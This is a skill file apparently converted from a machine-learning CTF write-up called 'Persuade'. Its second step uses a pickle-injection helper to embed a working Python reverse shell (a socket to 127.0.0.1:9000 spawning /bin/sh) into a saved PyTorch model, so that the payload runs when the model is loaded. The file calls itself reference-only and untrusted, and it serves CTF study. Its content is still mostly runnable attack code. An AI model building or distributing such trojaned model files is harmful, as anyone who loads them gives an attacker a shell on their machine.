---
id: challenge-persuade-ctf-solution-cf0d10
name: Persuade CTF Solution
description: Public persuade ml ctf challenge write-up for Persuade CTF Solution.
category: web
triggers: [persuade ctf solution, path_traversal, persuade ml ctf challenge, persuade, ctf, solution]
tools: [dirb, netcat, python, file, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-machine-learning-ctf-challenges-da34c37dbc19
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Persuade CTF Solution

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-machine-learning-ctf-challenges-da34c37dbc19.json` (`TECH-91AA1459844766BC`)
**Source validation:** `imported`

## When to use

- Persuade CTF Solution
- path_traversal
- Persuade ML CTF Challenge

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```python
#Note: This code works well in Google Colab
  
!pip install -q torch==2.0.1
!pip install -q transformers==4.31.0
!pip install -q scipy==1.11.1

import torch
import os
from transformers import AutoModelForSequenceClassification

# Save a model for sentiment analysis
model_directory = "SavedModels"
if not os.path.isdir(model_directory):
    os.mkdir(model_directory)

safe_model_path = os.path.join(model_directory, "saved_model.pt")

task = "sentiment"
MODEL = f"cardiffnlp/twitter-roberta-base-{task}"
# PT
model = AutoModelForSequenceClassification.from_pretrained(MODEL)
torch.save(model,safe_model_path)
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```python
#Note: This code works well in Google Colab

!git clone https://github.com/protectai/modelscan.git

import torch
import os
from modelscan.notebooks.utils.pickle_codeinjection import PickleInject, get_payload

command = "system"
malicious_code = """python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("127.0.0.1",9000));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
    """

unsafe_model_path = os.path.join(model_directory, "unsafe_model_pyshell.pt")

payload = get_payload(command, malicious_code)
torch.save(
    torch.load(safe_model_path),
    f=unsafe_model_path,
    pickle_module=PickleInject([payload]),
)
```

## Placeholders to review

`MODEL`, `AF_INET`, `SOCK_STREAM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
